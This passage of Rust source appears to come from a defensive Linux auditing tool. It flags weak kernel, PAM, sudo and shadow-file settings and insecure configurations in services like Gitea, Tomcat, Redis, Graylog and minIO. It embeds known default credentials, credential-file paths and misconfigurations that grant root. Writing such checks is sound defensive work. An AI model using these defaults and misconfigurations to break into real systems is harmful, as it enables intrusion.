    if let Some(v) = util::read_file("/proc/sys/kernel/core_pattern") {
        out.push(judge_core_pattern(v.trim()));
    }
    if let Some(text) = util::read_file("/etc/login.defs") {
        login_defs(&text, out);
    }
    password_modules(out);
    sudo_defaults(out);
    audit_daemon(ctx, out);
    secret_file_modes(out);
}

fn ok(detail: String) -> Finding {
    Finding::new(Severity::Info, "settings", "Security setting", detail)
}

fn weak(severity: Severity, detail: String) -> Finding {
    Finding::new(severity, "settings", "Weak security setting", detail)
}

fn judge_sysctl(s: &Sysctl, value: &str) -> Finding {
    if s.good.contains(&value) {
        return ok(format!("{}={}", s.key, value));
    }
    weak(s.severity, format!("{}={} ({})", s.key, value, s.why)).with_fix(format!(
        "If not intended: sysctl -w {}={} and persist in /etc/sysctl.d",
        s.key, s.good[0]
    ))
}

/// A leading `|` makes the kernel run that program as root on every crash.
fn judge_core_pattern(value: &str) -> Finding {
    let handler = value.strip_prefix('|').map(str::trim).unwrap_or("");
    let writable_dir = ["/tmp/", "/var/tmp/", "/dev/shm/", "/home/"]
        .iter()
        .any(|d| handler.starts_with(d));
    if writable_dir {
        return Finding::new(
            Severity::Critical,
            "settings",
            "Core-dump handler in a user-writable directory",
            format!("kernel.core_pattern={}", value),
        )
        .with_fix("Runs as root on any crash. Verify, then: sysctl -w kernel.core_pattern=core");
    }
    ok(format!("kernel.core_pattern={}", value))
}

fn login_defs(text: &str, out: &mut Vec<Finding>) {
    for line in text.lines() {
        let mut it = line.split_whitespace();
        let (Some(k), Some(v)) = (it.next(), it.next()) else { continue };
        match k {
            "PASS_MAX_DAYS" => {
                // 99999 (or -1) is the stock "never expires" value.
                let never = v.parse::<i64>().map(|d| !(0..=365).contains(&d)).unwrap_or(false);
                out.push(if never {
                    weak(Severity::Low, format!("PASS_MAX_DAYS={} (passwords never expire)", v))
                } else {
                    ok(format!("PASS_MAX_DAYS={}", v))
                });
            }
            "ENCRYPT_METHOD" => {
                let old = matches!(v.to_uppercase().as_str(), "DES" | "MD5");
                out.push(if old {
                    weak(Severity::Medium, format!("ENCRYPT_METHOD={} (fast to crack)", v))
                        .with_fix("Set ENCRYPT_METHOD SHA512 or YESCRYPT in /etc/login.defs")
                } else {
                    ok(format!("ENCRYPT_METHOD={}", v))
                });
            }
            "PASS_MIN_DAYS" | "PASS_MIN_LEN" | "UMASK" => out.push(ok(format!("{}={}", k, v))),
            _ => {}
        }
    }
}

/// Is password quality / lockout enforced anywhere in the PAM stack?
fn password_modules(out: &mut Vec<Finding>) {
    let names = util::list_dir("/etc/pam.d");
    if names.is_empty() {
        return; // no PAM (stock Alpine)
    }
    let stack: String = names
        .iter()
        .filter_map(|n| util::read_file(format!("/etc/pam.d/{}", n)))
        .collect::<Vec<_>>()
        .join("\n");
    for (label, modules) in [
        ("password quality", &["pam_pwquality.so", "pam_cracklib.so", "pam_passwdqc.so"][..]),
        ("lockout after failed logins", &["pam_faillock.so", "pam_tally2.so"][..]),
    ] {
        out.push(match active_module(&stack, modules) {
            Some(m) => ok(format!("PAM {}: {}", label, m)),
            None => weak(Severity::Low, format!("PAM {}: not configured", label)),
        });
    }
}

fn active_module<'a>(stack: &str, modules: &[&'a str]) -> Option<&'a str> {
    modules.iter().copied().find(|m| {
        stack.lines().any(|l| !l.trim_start().starts_with('#') && l.contains(m))
    })
}

fn sudo_defaults(out: &mut Vec<Finding>) {
    let mut files = vec!["/etc/sudoers".to_string()];
    files.extend(util::list_dir("/etc/sudoers.d").iter().map(|n| format!("/etc/sudoers.d/{}", n)));
    for path in files {
        // Unreadable sudoers is already reported as SKIPPED by `users`.
        let Some(text) = util::read_file(&path) else { continue };
        for line in text.lines().map(str::trim).filter(|l| l.starts_with("Defaults")) {
            if line.contains("!authenticate") {
                out.push(
                    Finding::new(
                        Severity::High,
                        "settings",
                        "sudo does not ask for a password",
                        format!("{}: {}", path, line),
                    )
                    .with_fix("Remove !authenticate (edit with visudo)"),
                );
            } else if line.contains("!env_reset") {
                out.push(weak(
                    Severity::Medium,
                    format!("{}: {} (caller's environment reaches root)", path, line),
                ));
            }
        }
    }
}

fn audit_daemon(ctx: &Ctx, out: &mut Vec<Finding>) {
    let running = util::list_dir("/proc")
        .iter()
        .filter(|n| n.bytes().all(|b| b.is_ascii_digit()))
        .filter_map(|pid| util::read_file(format!("/proc/{}/comm", pid)))
        .any(|comm| comm.trim() == "auditd");
    if running {
        out.push(ok("auditd: running".to_string()));
    } else if ctx.is_root || util::exists("/proc/1/comm") {
        // With /proc mounted hidepid a normal user cannot tell, so stay quiet.
        out.push(weak(Severity::Low, "auditd: not running".to_string()));
    }
}

/// Password-hash files must not be readable by everyone.
fn secret_file_modes(out: &mut Vec<Finding>) {
    for path in ["/etc/shadow", "/etc/gshadow", "/etc/shadow-", "/etc/gshadow-"] {
        let Some(mode) = util::mode_of(path).map(|m| m & 0o7777) else { continue };
        if mode & 0o004 != 0 {
            out.push(
                Finding::new(
                    Severity::High,
                    "settings",
                    "Password hashes readable by everyone",
                    format!("{} (mode {:o})", path, mode),
                )
                .with_fix(format!("chmod o-rwx {}", path)),
            );
        } else {
            out.push(ok(format!("{} mode={:o}", path, mode)));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn judges_sysctls() {
        let aslr = &SYSCTLS[0];
        assert_eq!(judge_sysctl(aslr, "2").severity, Severity::Info);
        assert_eq!(judge_sysctl(aslr, "0").severity, Severity::Medium);
    }

    #[test]
    fn core_pattern_only_alarms_on_writable_handler() {
        assert_eq!(judge_core_pattern("core").severity, Severity::Info);
        assert_eq!(
            judge_core_pattern("|/usr/lib/systemd/systemd-coredump %P").severity,
            Severity::Info
        );
        assert_eq!(judge_core_pattern("|/tmp/x %P").severity, Severity::Critical);
        // Writing a plain core file to /tmp runs nothing.
        assert_eq!(judge_core_pattern("/tmp/core.%p").severity, Severity::Info);
    }

    #[test]
    fn reads_login_defs_and_skips_comments() {
        let mut out = Vec::new();
        login_defs("#PASS_MAX_DAYS 1\nPASS_MAX_DAYS\t99999\nENCRYPT_METHOD MD5\nUMASK 022\n", &mut out);
        let got: Vec<_> = out.iter().map(|f| f.severity).collect();
        assert_eq!(got, [Severity::Low, Severity::Medium, Severity::Info]);
    }

    #[test]
    fn commented_pam_module_does_not_count() {
        assert_eq!(active_module("# auth required pam_faillock.so", &["pam_faillock.so"]), None);
        assert_eq!(
            active_module("auth required pam_faillock.so", &["pam_faillock.so"]),
            Some("pam_faillock.so")
        );
    }
}
```

## `src/checks/apps.rs`

```rust
//! Application-specific configuration checks for services commonly seen in
//! CCDC environments (WordPress, MediaWiki, Gitea, Keycloak, Grafana, Magento,
//! Tomcat, Jenkins, phpMyAdmin, Redis, MongoDB, Samba, NFS, vsftpd, Nextcloud,
//! Docker, Elasticsearch, Graylog, minIO, Joomla, Drupal).
//!
//! All checks are read-only: they open known config files and flag default
//! credentials and insecure settings. Each app, when found, also emits one INFO
//! "detected" line so the operator sees the inventory.
//!
//! Caller: `checks::run_all`.

use super::creds::looks_weak;
use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

/// Web document roots searched for PHP apps.
const WEBROOTS: &[&str] = &[
    "/var/www",
    "/var/www/html",
    "/srv/www",
    "/srv/http",
    "/usr/share/nginx/html",
    "/usr/share/webapps",
    "/opt",
];

pub fn run(_ctx: &Ctx, out: &mut Vec<Finding>) {
    wordpress(out);
    mediawiki(out);
    gitea(out);
    keycloak(out);
    grafana(out);
    magento(out);
    tomcat(out);
    jenkins(out);
    phpmyadmin(out);
    nextcloud(out);
    joomla(out);
    drupal(out);
    redis(out);
    mongodb(out);
    elasticsearch(out);
    samba(out);
    nfs(out);
    ftp(out);
    docker_daemon(out);
    graylog(out);
    minio(out);
    ntopng(out);
    artifactory(out);
}

// ---------- helpers ----------

/// Return (path, contents) for the first of `paths` that exists and reads.
fn first(paths: &[&str]) -> Option<(String, String)> {
    for p in paths {
        if let Some(c) = util::read_file(p) {
            return Some((p.to_string(), c));
        }
    }
    None
}

/// Find a named config file under the web roots and return (path, contents).
/// De-duplicated by canonical path, since the web roots overlap
/// (e.g. /var/www and /var/www/html).
fn find_in_webroots(filename: &str) -> Vec<(String, String)> {
    let mut seen = std::collections::HashSet::new();
    let mut v = Vec::new();
    for root in WEBROOTS {
        for path in util::find_files(root, filename, 4) {
            let canon = std::fs::canonicalize(&path)
                .map(|p| p.to_string_lossy().into_owned())
                .unwrap_or_else(|_| path.clone());
            if !seen.insert(canon) {
                continue;
            }
            if let Some(c) = util::read_file(&path) {
                v.push((path, c));
            }
        }
    }
    v
}

/// Value of an ini/conf setting: matches `key = val`, `key: val`, or `key val`.
/// Case-insensitive key; ignores `#` and `;` comment lines; strips quotes.
fn conf_val(text: &str, key: &str) -> Option<String> {
    for raw in text.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        let (k, v) = if let Some((k, v)) = line.split_once('=') {
            (k, v)
        } else if let Some((k, v)) = line.split_once(':') {
            (k, v)
        } else if let Some((k, v)) = line.split_once(char::is_whitespace) {
            (k, v)
        } else {
            continue;
        };
        if k.trim().eq_ignore_ascii_case(key) {
            return Some(v.trim().trim_matches('"').trim_matches('\'').to_string());
        }
    }
    None
}

/// Extract the value from a PHP `define('NAME', 'value')` statement.
fn php_define(text: &str, name: &str) -> Option<String> {
    for line in text.lines() {
        let l = line.trim();
        if l.starts_with("//") || l.starts_with('#') {
            continue;
        }
        if l.contains("define(") && l.contains(name) {
            let after = l.splitn(2, ',').nth(1)?;
            return Some(unquote_php(after));
        }
    }
    None
}

/// Extract RHS of a PHP `$var = 'value';` or `'key' => 'value',`.
fn php_assign(text: &str, needle: &str) -> Option<String> {
    for line in text.lines() {
        let l = line.trim();
        if l.starts_with("//") || l.starts_with('#') {
            continue;
        }
        if l.contains(needle) && l.contains('=') {
            let rhs = if l.contains("=>") {
                l.rsplitn(2, "=>").next()
            } else {
                l.splitn(2, '=').nth(1)
            };
            if let Some(r) = rhs {
                return Some(unquote_php(r));
            }
        }
    }
    None
}

fn unquote_php(s: &str) -> String {
    let s = s.trim().trim_end_matches(';').trim();
    let s = s.trim_end_matches(')').trim();
    let s = s.trim_end_matches(',').trim();
    s.trim_matches('"').trim_matches('\'').to_string()
}

fn detected(out: &mut Vec<Finding>, app: &str, path: &str) {
    out.push(Finding::new(
        Severity::Info,
        "apps",
        format!("{} detected", app),
        path.to_string(),
    ));
}

// ---------- WordPress ----------

fn wordpress(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("wp-config.php") {
        detected(out, "WordPress", &path);

        if let Some(pw) = php_define(&text, "DB_PASSWORD") {
            if looks_weak(&pw) {
                out.push(
                    Finding::new(
                        Severity::High,
                        "apps",
                        "WordPress weak/empty DB password",
                        format!("{} (DB_PASSWORD=\"{}\")", path, pw),
                    )
                    .with_fix("Set a strong DB password and update wp-config.php".to_string()),
                );
            }
        }
        if text.contains("put your unique phrase here") {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "WordPress default secret keys/salts",
                    path.clone(),
                )
                .with_fix(
                    "Replace AUTH_KEY..NONCE_SALT with fresh values from api.wordpress.org/secret-key"
                        .to_string(),
                ),
            );
        }
        if text.contains("$table_prefix = 'wp_'") || text.contains("$table_prefix  = 'wp_'") {
            out.push(Finding::new(
                Severity::Low,
                "apps",
                "WordPress default table prefix wp_",
                path.clone(),
            ));
        }
        if text.contains("define('WP_DEBUG', true)") || text.contains("define( 'WP_DEBUG', true )")
        {
            out.push(Finding::new(Severity::Low, "apps", "WordPress debug mode on", path.clone()));
        }
    }
}

// ---------- MediaWiki ----------

fn mediawiki(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("LocalSettings.php") {
        detected(out, "MediaWiki", &path);
        if let Some(pw) = php_assign(&text, "wgDBpassword") {
            if looks_weak(&pw) {
                out.push(
                    Finding::new(
                        Severity::High,
                        "apps",
                        "MediaWiki weak/empty DB password",
                        format!("{} (wgDBpassword=\"{}\")", path, pw),
                    )
                    .with_fix("Set a strong $wgDBpassword".to_string()),
                );
            }
        }
        if let Some(k) = php_assign(&text, "wgSecretKey") {
            if k.is_empty() || k.len() < 16 {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "MediaWiki weak/empty $wgSecretKey",
                    path.clone(),
                ));
            }
        }
    }
}

// ---------- Gitea ----------

fn gitea(out: &mut Vec<Finding>) {
    let mut configs = vec![];
    if let Some(c) = first(&[
        "/etc/gitea/app.ini",
        "/var/lib/gitea/custom/conf/app.ini",
        "/data/gitea/conf/app.ini",
    ]) {
        configs.push(c);
    }
    for root in ["/opt", "/var/lib", "/data"] {
        for p in util::find_files(root, "app.ini", 4) {
            if let Some(t) = util::read_file(&p) {
                if t.contains("[repository]") || t.contains("[server]") || t.contains("RUN_USER") {
                    configs.push((p, t));
                }
            }
        }
    }
    configs.dedup_by(|a, b| a.0 == b.0);

    for (path, text) in configs {
        detected(out, "Gitea", &path);

        if conf_val(&text, "INSTALL_LOCK").map(|v| v.eq_ignore_ascii_case("false")).unwrap_or(false)
        {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "apps",
                    "Gitea installer unlocked (INSTALL_LOCK=false)",
                    path.clone(),
                )
                .with_fix("Set INSTALL_LOCK=true in [security]; open installer allows takeover"
                    .to_string()),
            );
        }
        if conf_val(&text, "RUN_USER").as_deref() == Some("root") {
            out.push(
                Finding::new(Severity::High, "apps", "Gitea running as root", path.clone())
                    .with_fix("Run Gitea as a dedicated unprivileged user".to_string()),
            );
        }
        if let Some(sk) = conf_val(&text, "SECRET_KEY") {
            if sk.is_empty() || sk.len() < 16 {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "Gitea weak/empty SECRET_KEY",
                    path.clone(),
                ));
            }
        }
        if let Some(pw) = conf_val(&text, "PASSWD") {
            if looks_weak(&pw) {
                out.push(Finding::new(
                    Severity::High,
                    "apps",
                    "Gitea weak/empty DB password",
                    format!("{} (PASSWD=\"{}\")", path, pw),
                ));
            }
        }
    }
}

// ---------- Keycloak ----------

fn keycloak(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&[
        "/opt/keycloak/conf/keycloak.conf",
        "/etc/keycloak/keycloak.conf",
        "/opt/jboss/keycloak/standalone/configuration/keycloak.conf",
    ]) {
        detected(out, "Keycloak", &path);
        if conf_val(&text, "http-enabled").as_deref() == Some("true") {
            out.push(
                Finding::new(
                    Severity::Medium,
                    "apps",
                    "Keycloak HTTP (no TLS) enabled",
                    path.clone(),
                )
                .with_fix("Prefer HTTPS; set http-enabled=false behind a TLS proxy".to_string()),
            );
        }
    }
    let env_files = [
        "/opt/keycloak/.env",
        "/etc/keycloak/keycloak.env",
        "/etc/default/keycloak",
        "/etc/sysconfig/keycloak",
    ];
    for (path, text) in env_files
        .iter()
        .filter_map(|p| util::read_file(p).map(|c| (p.to_string(), c)))
    {
        let admin_user = conf_val(&text, "KEYCLOAK_ADMIN")
            .or_else(|| conf_val(&text, "KC_BOOTSTRAP_ADMIN_USERNAME"));
        let admin_pw = conf_val(&text, "KEYCLOAK_ADMIN_PASSWORD")
            .or_else(|| conf_val(&text, "KC_BOOTSTRAP_ADMIN_PASSWORD"));
        if admin_user.is_some() {
            detected(out, "Keycloak", &path);
        }
        if let Some(pw) = admin_pw {
            if looks_weak(&pw) {
                out.push(
                    Finding::new(
                        Severity::Critical,
                        "apps",
                        "Keycloak default/weak admin password",
                        format!("{} (admin password=\"{}\")", path, pw),
                    )
                    .with_fix("Change the Keycloak admin password immediately".to_string()),
                );
            }
        }
    }
}

// ---------- Grafana ----------

fn grafana(out: &mut Vec<Finding>) {
    if let Some((path, text)) =
        first(&["/etc/grafana/grafana.ini", "/opt/grafana/conf/defaults.ini"])
    {
        detected(out, "Grafana", &path);
        if let Some(pw) = conf_val(&text, "admin_password") {
            if looks_weak(&pw) {
                out.push(
                    Finding::new(
                        Severity::Critical,
                        "apps",
                        "Grafana default/weak admin password",
                        format!("{} (admin_password=\"{}\")", path, pw),
                    )
                    .with_fix("Set a strong admin_password and restart grafana".to_string()),
                );
            }
        }
        if conf_val(&text, "allow_sign_up").as_deref() == Some("true") {
            out.push(Finding::new(
                Severity::Medium,
                "apps",
                "Grafana open sign-up enabled",
                path.clone(),
            ));
        }
    }
}

// ---------- Magento ----------

fn magento(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("env.php") {
        if !(text.contains("'crypt'") || (text.contains("'db'") && text.contains("'backend'"))) {
            continue;
        }
        detected(out, "Magento", &path);
        if let Some(pw) = php_assign(&text, "'password'") {
            if looks_weak(&pw) {
                out.push(Finding::new(
                    Severity::High,
                    "apps",
                    "Magento weak/empty DB password",
                    format!("{} (db password=\"{}\")", path, pw),
                ));
            }
        }
    }
}

// ---------- Tomcat ----------

fn tomcat(out: &mut Vec<Finding>) {
    let mut files = Vec::new();
    for root in ["/opt", "/usr/share", "/etc", "/var/lib"] {
        for p in util::find_files(root, "tomcat-users.xml", 4) {
            files.push(p);
        }
    }
    for path in files {
        let Some(text) = util::read_file(&path) else { continue };
        detected(out, "Tomcat", &path);
        for line in text.lines() {
            if !line.contains("<user") {
                continue;
            }
            let user = attr(line, "username");
            let pass = attr(line, "password");
            let roles = attr(line, "roles").unwrap_or_default();
            if let (Some(u), Some(p)) = (user, pass) {
                let privileged = roles.contains("manager") || roles.contains("admin");
                if looks_weak(&p) || u.eq_ignore_ascii_case(&p) {
                    let sev = if privileged { Severity::Critical } else { Severity::High };
                    out.push(
                        Finding::new(
                            sev,
                            "apps",
                            "Tomcat weak manager/admin credentials",
                            format!("{} ({}:{} roles={})", path, u, p, roles),
                        )
                        .with_fix(
                            "Change tomcat-users.xml credentials; restrict manager roles"
                                .to_string(),
                        ),
                    );
                }
            }
        }
    }
}

/// Pull an XML attribute value: attr(line, "username") from `username="x"`.
fn attr(line: &str, name: &str) -> Option<String> {
    let pat = format!("{}=\"", name);
    let start = line.find(&pat)? + pat.len();
    let rest = &line[start..];
    let end = rest.find('"')?;
    Some(rest[..end].to_string())
}

// ---------- Jenkins ----------

fn jenkins(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/var/lib/jenkins/config.xml"]) {
        detected(out, "Jenkins", &path);
        if text.contains("<useSecurity>false</useSecurity>") {
            out.push(
                Finding::new(Severity::Critical, "apps", "Jenkins security disabled", path.clone())
                    .with_fix("Enable security; anonymous users may have full control".to_string()),
            );
        }
    }
}

// ---------- phpMyAdmin ----------

fn phpmyadmin(out: &mut Vec<Finding>) {
    let mut files = find_in_webroots("config.inc.php");
    if let Some(c) = first(&["/etc/phpmyadmin/config.inc.php"]) {
        files.push(c);
    }
    for (path, text) in files {
        detected(out, "phpMyAdmin", &path);
        if let Some(bf) = php_assign(&text, "blowfish_secret") {
            if bf.is_empty() {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "phpMyAdmin empty blowfish_secret",
                    path.clone(),
                ));
            }
        }
        if text.contains("AllowNoPassword'] = true") || text.contains("AllowNoPassword'] = TRUE") {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "phpMyAdmin allows login with no password",
                    path.clone(),
                )
                .with_fix("Set AllowNoPassword=false".to_string()),
            );
        }
    }
}

// ---------- Nextcloud ----------

fn nextcloud(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("config.php") {
        if !text.contains("'dbpassword'") && !text.contains("'instanceid'") {
            continue;
        }
        detected(out, "Nextcloud", &path);
        if let Some(pw) = php_assign(&text, "'dbpassword'") {
            if looks_weak(&pw) {
                out.push(Finding::new(
                    Severity::High,
                    "apps",
                    "Nextcloud weak/empty DB password",
                    format!("{} (dbpassword=\"{}\")", path, pw),
                ));
            }
        }
    }
}

// ---------- Joomla ----------

fn joomla(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("configuration.php") {
        if !text.contains("class JConfig") && !text.contains("public $secret") {
            continue;
        }
        detected(out, "Joomla", &path);
        if let Some(pw) = php_assign(&text, "public $password") {
            if looks_weak(&pw) {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "Joomla weak/empty DB password",
                    format!("{} (db password=\"{}\")", path, pw),
                ));
            }
        }
    }
}

// ---------- Drupal ----------

fn drupal(out: &mut Vec<Finding>) {
    for (path, text) in find_in_webroots("settings.php") {
        if !text.contains("$databases") && !text.contains("drupal") {
            continue;
        }
        detected(out, "Drupal", &path);
    }
}

// ---------- Redis ----------

fn redis(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/redis/redis.conf", "/etc/redis.conf"]) {
        detected(out, "Redis", &path);
        let has_auth = text.lines().any(|l| {
            let l = l.trim();
            l.starts_with("requirepass") && !l.starts_with("# ")
        });
        if !has_auth {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "Redis has no requirepass (unauthenticated)",
                    path.clone(),
                )
                .with_fix("Set requirepass to a strong value".to_string()),
            );
        }
        if conf_val(&text, "protected-mode").as_deref() == Some("no") {
            out.push(Finding::new(
                Severity::High,
                "apps",
                "Redis protected-mode disabled",
                path.clone(),
            ));
        }
        if let Some(bind) = conf_val(&text, "bind") {
            if bind.contains("0.0.0.0") {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "Redis bound to all interfaces",
                    format!("{} (bind {})", path, bind),
                ));
            }
        }
    }
}

// ---------- MongoDB ----------

fn mongodb(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/mongod.conf", "/etc/mongodb.conf"]) {
        detected(out, "MongoDB", &path);
        let low = text.to_lowercase();
        let auth_enabled =
            low.contains("authorization: enabled") || low.contains("authorization=enabled");
        if !auth_enabled {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "MongoDB authorization not enabled",
                    path.clone(),
                )
                .with_fix("Enable security.authorization".to_string()),
            );
        }
        if text.contains("0.0.0.0") {
            out.push(Finding::new(
                Severity::Medium,
                "apps",
                "MongoDB bound to all interfaces",
                path.clone(),
            ));
        }
    }
}

// ---------- Elasticsearch ----------

fn elasticsearch(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/elasticsearch/elasticsearch.yml"]) {
        detected(out, "Elasticsearch", &path);
        if text.to_lowercase().contains("xpack.security.enabled: false") {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "Elasticsearch security disabled",
                    path.clone(),
                )
                .with_fix("Set xpack.security.enabled: true".to_string()),
            );
        }
        if text.contains("network.host: 0.0.0.0") {
            out.push(Finding::new(
                Severity::Medium,
                "apps",
                "Elasticsearch bound to all interfaces",
                path.clone(),
            ));
        }
    }
}

// ---------- Samba ----------

fn samba(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/samba/smb.conf"]) {
        detected(out, "Samba", &path);
        let low = text.to_lowercase();
        if low.contains("map to guest = bad user")
            || low.lines().any(|l| l.trim() == "guest ok = yes")
        {
            out.push(
                Finding::new(Severity::Medium, "apps", "Samba guest access enabled", path.clone())
                    .with_fix("Disable guest access unless a scored share needs it".to_string()),
            );
        }
        if low.contains("security = share") {
            out.push(Finding::new(
                Severity::High,
                "apps",
                "Samba legacy 'security = share'",
                path.clone(),
            ));
        }
    }
}

// ---------- NFS ----------

fn nfs(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/exports"]) {
        let active: Vec<&str> = text
            .lines()
            .map(|l| l.trim())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .collect();
        if active.is_empty() {
            return;
        }
        detected(out, "NFS exports", &path);
        for line in active {
            if line.contains("no_root_squash") {
                out.push(
                    Finding::new(
                        Severity::High,
                        "apps",
                        "NFS export with no_root_squash",
                        format!("{}: {}", path, line),
                    )
                    .with_fix(
                        "Remove no_root_squash; it lets remote root write as local root".to_string(),
                    ),
                );
            }
            if line.contains("*(") || line.contains("* (") || line.contains("0.0.0.0/0") {
                out.push(Finding::new(
                    Severity::High,
                    "apps",
                    "NFS export to all hosts",
                    format!("{}: {}", path, line),
                ));
            }
            if line.contains("insecure") {
                out.push(Finding::new(
                    Severity::Medium,
                    "apps",
                    "NFS export marked insecure",
                    format!("{}: {}", path, line),
                ));
            }
        }
    }
}

// ---------- FTP (vsftpd / proftpd) ----------

fn ftp(out: &mut Vec<Finding>) {
    for (path, text) in ["/etc/vsftpd.conf", "/etc/vsftpd/vsftpd.conf", "/etc/proftpd/proftpd.conf"]
        .iter()
        .filter_map(|p| util::read_file(p).map(|c| (p.to_string(), c)))
    {
        detected(out, "FTP server", &path);
        let low = text.to_lowercase();
        if low.lines().any(|l| l.trim() == "anonymous_enable=yes") || low.contains("<anonymous ") {
            out.push(
                Finding::new(Severity::High, "apps", "FTP anonymous access enabled", path.clone())
                    .with_fix(
                        "Disable anonymous FTP unless a scored service requires it".to_string(),
                    ),
            );
        }
        if low.contains("anon_upload_enable=yes") {
            out.push(Finding::new(
                Severity::High,
                "apps",
                "FTP anonymous upload enabled",
                path.clone(),
            ));
        }
    }
}

// ---------- Docker daemon ----------

fn docker_daemon(out: &mut Vec<Finding>) {
    if let Some((path, text)) = first(&["/etc/docker/daemon.json"]) {
        detected(out, "Docker daemon config", &path);
        if text.contains("tcp://0.0.0.0:2375") || text.contains("tcp://0.0.0.0:2376") {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "apps",
                    "Docker daemon exposed on TCP",
                    format!("{} (remote API bound to 0.0.0.0)", path),
                )
                .with_fix(
                    "Remote Docker API grants root; unbind it or require TLS+auth".to_string(),
                ),
            );
        }
    }
}

// ---------- Graylog ----------

fn graylog(out: &mut Vec<Finding>) {
    if let Some((path, text)) =
        first(&["/etc/graylog/server/server.conf", "/opt/graylog/conf/server.conf"])
    {
        detected(out, "Graylog", &path);
        if let Some(sec) = conf_val(&text, "password_secret") {
            if sec.is_empty() {
                out.push(Finding::new(
                    Severity::High,
                    "apps",
                    "Graylog empty password_secret",
                    path.clone(),
                ));
            }
        }
        // sha256("admin")
        const ADMIN_SHA2: &str =
            "8c6976e5b5410415bde908bd4dee15dfb167a9c873fc4bb8a81f6f2ab448a918";
        if let Some(h) = conf_val(&text, "root_password_sha2") {
            if h.eq_ignore_ascii_case(ADMIN_SHA2) {
                out.push(
                    Finding::new(
                        Severity::Critical,
                        "apps",
                        "Graylog default admin password ('admin')",
                        path.clone(),
                    )
                    .with_fix(
                        "Change root_password_sha2 to the hash of a strong password".to_string(),
                    ),
                );
            }
        }
    }
}

// ---------- minIO ----------

fn minio(out: &mut Vec<Finding>) {
    for (path, text) in [
        "/etc/default/minio",
        "/etc/minio/minio.conf",
        "/etc/conf.d/minio",
        "/opt/minio/.env",
    ]
    .iter()
        .filter_map(|p| util::read_file(p).map(|c| (p.to_string(), c)))
    {
        detected(out, "minIO", &path);
        let user =
            conf_val(&text, "MINIO_ROOT_USER").or_else(|| conf_val(&text, "MINIO_ACCESS_KEY"));
        let pass =
            conf_val(&text, "MINIO_ROOT_PASSWORD").or_else(|| conf_val(&text, "MINIO_SECRET_KEY"));
        let default = user.as_deref() == Some("minioadmin")
            || pass.as_deref() == Some("minioadmin")
            || pass.as_deref().map(looks_weak).unwrap_or(false);
        if default {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "apps",
                    "minIO default/weak root credentials",
                    format!("{} (root user/password)", path),
                )
                .with_fix("Change MINIO_ROOT_USER/PASSWORD from minioadmin defaults".to_string()),
            );
        }
    }
}

// ---------- ntopng ----------

fn ntopng(out: &mut Vec<Finding>) {
    // ntopng.conf is one option per line, e.g. "--http-port=3000", "-N".
    let mut configs = Vec::new();
    if let Some(c) = first(&["/etc/ntopng/ntopng.conf", "/etc/ntopng.conf"]) {
        configs.push(c);
    }
    for p in util::find_files("/opt", "ntopng.conf", 3) {
        if let Some(t) = util::read_file(&p) {
            configs.push((p, t));
        }
    }
    configs.dedup_by(|a, b| a.0 == b.0);

    for (path, text) in configs {
        detected(out, "ntopng", &path);

        // Authentication turned off: "--disable-login" (optionally "=1") or "-N".
        let auth_off = text.lines().any(|l| {
            let t = l.trim();
            t == "-N" || t.starts_with("--disable-login")
        });
        if auth_off {
            out.push(
                Finding::new(
                    Severity::High,
                    "apps",
                    "ntopng web login disabled",
                    path.clone(),
                )
                .with_fix("Remove --disable-login / -N so the web UI requires authentication"
                    .to_string()),
            );
        }

        // Running as root (-u/--user=root) drops no privileges.
        let user = conf_val(&text, "--user").or_else(|| conf_val(&text, "-u"));
        if user.as_deref() == Some("root") {
            out.push(
                Finding::new(Severity::Medium, "apps", "ntopng running as root", path.clone())
                    .with_fix("Run ntopng as the unprivileged 'ntopng' user (-u ntopng)"
                        .to_string()),
            );
        }
    }
}

// ---------- jFrog Artifactory ----------

fn artifactory(out: &mut Vec<Finding>) {
    // system.yaml holds DB credentials (admin password lives in the DB, not here).
    let mut configs = Vec::new();
    if let Some(c) = first(&[
        "/opt/jfrog/artifactory/var/etc/system.yaml",
        "/etc/opt/jfrog/artifactory/system.yaml",
        "/var/opt/jfrog/artifactory/etc/system.yaml",
    ]) {
        configs.push(c);
    }
    for root in ["/opt/jfrog", "/etc/opt/jfrog", "/var/opt/jfrog"] {
        for p in util::find_files(root, "system.yaml", 5) {
            if let Some(t) = util::read_file(&p) {
                configs.push((p, t));
            }
        }
    }
    configs.dedup_by(|a, b| a.0 == b.0);

    for (path, text) in configs {
        detected(out, "jFrog Artifactory", &path);
        // DB password under the database: block (YAML "password: <val>").
        if let Some(pw) = conf_val(&text, "password") {
            if looks_weak(&pw) {
                out.push(
                    Finding::new(
                        Severity::High,
                        "apps",
                        "Artifactory weak/empty DB password",
                        format!("{} (database password=\"{}\")", path, pw),
                    )
                    .with_fix("Set a strong DB password in system.yaml".to_string()),
                );
            }
        }
    }

